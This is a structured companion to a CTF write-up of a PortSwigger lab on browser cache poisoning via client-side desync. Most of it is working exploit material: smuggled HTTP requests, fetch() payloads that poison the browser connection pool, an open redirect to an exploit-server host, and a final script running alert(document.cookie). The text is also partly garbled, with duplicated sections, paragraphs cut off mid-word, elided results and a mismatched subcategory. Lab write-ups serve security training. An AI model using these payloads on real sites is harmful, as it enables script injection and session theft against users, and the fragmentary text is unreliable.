# Browser cache poisoning via client-side desync

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AFABC511EB1DC828`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-21/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-21/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Browser cache poisoning via client-side desync! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Browser cache poisoning via client-side desync! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Objective

Reproduce the documented solution for Browser cache poisoning via client-side desync and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Confirm the client-side desync vector
- Confirm the client-side desync vector (command 2)
- Trigger the desync from a browser
- Trigger the desync from a browser (command 2)

## Tools

burpsuite, file

## Phases

### analysis: Confirm the client-side desync vector

It's important to note that some secure servers respond without waiting for the body but still parse it correctly when it arrives. Other servers don't handle the Content-Length correctly but close the connection immediately after responding, making them unexploitable. To filter these out, try sending two requests down the same connection to see if you can use the body of the first request to affect the response to the second one, just like you would when probing for CL.0 request smuggling. To do

Documented artifact:
POST /resources/labheader/js/labHeader.js HTTP/1.1
Host: 0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

GET /404pls HTTP/1.1
X-Foo: x

### analysis: Confirm the client-side desync vector (command 2)

It's important to note that some secure servers respond without waiting for the body but still parse it correctly when it arrives. Other servers don't handle the Content-Length correctly but close the connection immediately after responding, making them unexploitable. To filter these out, try sending two requests down the same connection to see if you can use the body of the first request to affect the response to the second one, just like you would when probing for CL.0 request smuggling. To do

Documented artifact:
GET / HTTP/1.1
Host: 0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net

### analysis: Trigger the desync from a browser

Once you’ve identified a suitable vector using Burp, it’s important to confirm that you can replicate the desync in a browser. Browser requirements: To reduce the chance of any interference and ensure that your test simulates an arbitrary victim’s browser as closely as possible: Use a browser that is not proxying traffic through Burp Suite - using any HTTP proxy can have a significant impact on the success of your attacks. We recommend Chrome as its developer tools provide some useful troublesho

```js
fetch('https://vulnerable-website.com/vulnerable-endpoint', {
    method: 'POST',
    body: 'GET /hopefully404 HTTP/1.1\r\nFoo: x', // malicious prefix
    mode: 'no-cors', // ensures the connection ID is visible on the Network tab
    credentials: 'include' // poisons the "with-cookies" connection pool
}).then(() => {
    location = 'https://vulnerable-website.com/' // uses the poisoned connection
})
```

### analysis: Trigger the desync from a browser (command 2)

Once you’ve identified a suitable vector using Burp, it’s important to confirm that you can replicate the desync in a browser. Browser requirements: To reduce the chance of any interference and ensure that your test simulates an arbitrary victim’s browser as closely as possible: Use a browser that is not proxying traffic through Burp Suite - using any HTTP proxy can have a significant impact on the success of your attacks. We recommend Chrome as its developer tools provide some useful troublesho

```js
fetch('https://vulnerable-website.com/redirect-me', {
    method: 'POST',
    body: 'GET /hopefully404 HTTP/1.1\r\nFoo: x',
    mode: 'cors',
    credentials: 'include'
}).catch(() => {
    location = 'https://vulnerable-website.com/'
})
```

### analysis: Trigger the desync from a browser (command 3)

Once you’ve identified a suitable vector using Burp, it’s important to confirm that you can replicate the desync in a browser. Browser requirements: To reduce the chance of any interference and ensure that your test simulates an arbitrary victim’s browser as closely as possible: Use a browser that is not proxying traffic through Burp Suite - using any HTTP proxy can have a significant impact on the success of your attacks. We recommend Chrome as its developer tools provide some useful troublesho

```js
fetch('https://0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net/%2e%2e%2f', {
    method: 'POST',
    body: 'GET /404pls HTTP/1.1\r\nX-Foo: x', // malicious prefix
    mode: 'cors', // ensures the connection ID is visible on the Network tab
    credentials: 'include' // poisons the "with-cookies" connection pool
}).catch(() => {
        fetch('https://0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net', {
        mode: 'no-cors',
        credentials: 'include'
    })
})
```

### analysis: Identify a gadget that enables you to trigger an open redirect

At the beginning, we found that when we reach to /resources/labheader/js/labHeader.js, it'll redirect us to /resources/labheader/js/labheader.js. With that said, it seems like the server normalizes requests with uppercase characters in the path by redirecting them to the equivalent lowercase path. Let's try it! Now, this can potentially still be used for an *open redirect* if the server lets you use a protocol-relative URL in the path: Nice! We found an open redirect vulnerability! Note that thi

Documented artifact:
GET //exploit-0af6007803d9848ac020db8601250091.exploit-server.net//TeSt HTTP/1.1
Host: 0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net

### analysis: Poisoning the cache with a redirect

Once you've found a CSD vector and confirmed that you can replicate it in a browser, you need to identify a suitable redirect gadget. After that, poisoning the cache is fairly straightforward. First, tweak your proof of concept so that the smuggled prefix will trigger a redirect to the domain where you'll host your malicious payload. Next, change the follow-up request to a direct request for the target JavaScript file. The resulting code should look something like this: This will poison the cach

Documented artifact:

    fetch('https://vulnerable-website.com/desync-vector', {
        method: 'POST',
        body: 'GET /redirect-me HTTP/1.1\r\nFoo: x',
        credentials: 'include',
        mode: 'no-cors'
    }).then(() => {
        location = 'https://vulnerable-website.com/resources/target.js'
    })

**Expected:** [...]

[...]

### analysis: Poisoning the cache with a redirect (command 2)

Once you've found a CSD vector and confirmed that you can replicate it in a browser, you need to identify a suitable redirect gadget. After that, poisoning the cache is fairly straightforward. First, tweak your proof of concept so that the smuggled prefix will trigger a redirect to the domain where you'll host your malicious payload. Next, change the follow-up request to a direct request for the target JavaScript file. The resulting code should look something like this: This will poison the cach

Documented artifact:
POST /../ HTTP/1.1
Host: 0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

GET //exploit-0af6007803d9848ac020db8601250091.exploit-server.net/ExPlOiT HTTP/1.1
X-Foo: x

**Expected:** [...]

[...]

### analysis: Poisoning the cache with a redirect (command 3)

Once you've found a CSD vector and confirmed that you can replicate it in a browser, you need to identify a suitable redirect gadget. After that, poisoning the cache is fairly straightforward. First, tweak your proof of concept so that the smuggled prefix will trigger a redirect to the domain where you'll host your malicious payload. Next, change the follow-up request to a direct request for the target JavaScript file. The resulting code should look something like this: This will poison the cach

Documented artifact:
GET /resources/js/analytics.js HTTP/1.1
Host: 0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net

**Expected:** [...]

[...]

### analysis: Trigger the desync from a browser again

Before we continue, make sure that we clear the cache first: Browser testing payload: Note: This time we want to redirect our browser to the exploit server. So that the /resources/js/analytics.js will be poisoned with our own exploit server one. When the browser attempts to import the resource on the target site, it will use its poisoned cache entry and be redirected back to your malicious page for a third time. We should able to land on the exploit server's "Hello world" page. On the Network ta

```js
fetch('https://0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net/..%2f', {
    method: 'POST',
    body: 'GET //exploit-0af6007803d9848ac020db8601250091.exploit-server.net/eXpLoIt HTTP/1.1\r\nX-Foo: x', // malicious prefix
    credentials: 'include', // poisons the "with-cookies" connection pool
    mode: 'no-cors' // ensures the connection ID is visible on the Network tab
}).then(() => {
    location='https://0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net/resources/js/analytics.js'
})
```

### exploitation: Combine these to craft an exploit that causes the victim's browser to poison its cache with a malicious resource import that calls `alert(document.cookie)` from the context of the main lab domain

At this stage, you've laid the foundations for an attack, but the final challenge is working out how to deliver a potentially harmful payload. Initially, the victim's browser loads your malicious page as HTML and executes the nested JavaScript in the context of your own domain. When it eventually attempts to import the JavaScript resource on the target domain and gets redirected to your malicious page, you'll notice that the script doesn't execute. This is because you're still serving HTML when

```js
alert(1);
/*

    fetch( ... )

*/
```

### exploitation: Combine these to craft an exploit that causes the victim's browser to poison its cache with a malicious resource import that calls `alert(document.cookie)` from the context of the main lab domain (command 2)

At this stage, you've laid the foundations for an attack, but the final challenge is working out how to deliver a potentially harmful payload. Initially, the victim's browser loads your malicious page as HTML and executes the nested JavaScript in the context of your own domain. When it eventually attempts to import the JavaScript resource on the target domain and gets redirected to your malicious page, you'll notice that the script doesn't execute. This is because you're still serving HTML when

```js
alert(document.cookie);
/*

    const labURL = "https://0a4c002e03e58448c00fdcfe00e90072.h1-web-security-academy.net";
    const exploitHost = "exploit-0af6007803d9848ac020db8601250091.exploit-server.net";

    if(window.name != 'skip'){
        window.name = 'skip';
        fetch(`${labURL}/..%2f`, { method: 'POST', body: `GET //${exploitHost}/eXpLoIt HTTP/1.1\r\nFoo: x`, credentials: 'include', mode: 'no-cors' }).then(() => {location=`${labURL}/resources/js/analytics.js`} );
    } else {
        window.name = '';
        location = `${labURL}/login`;
    }

*/
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-21/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-21/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
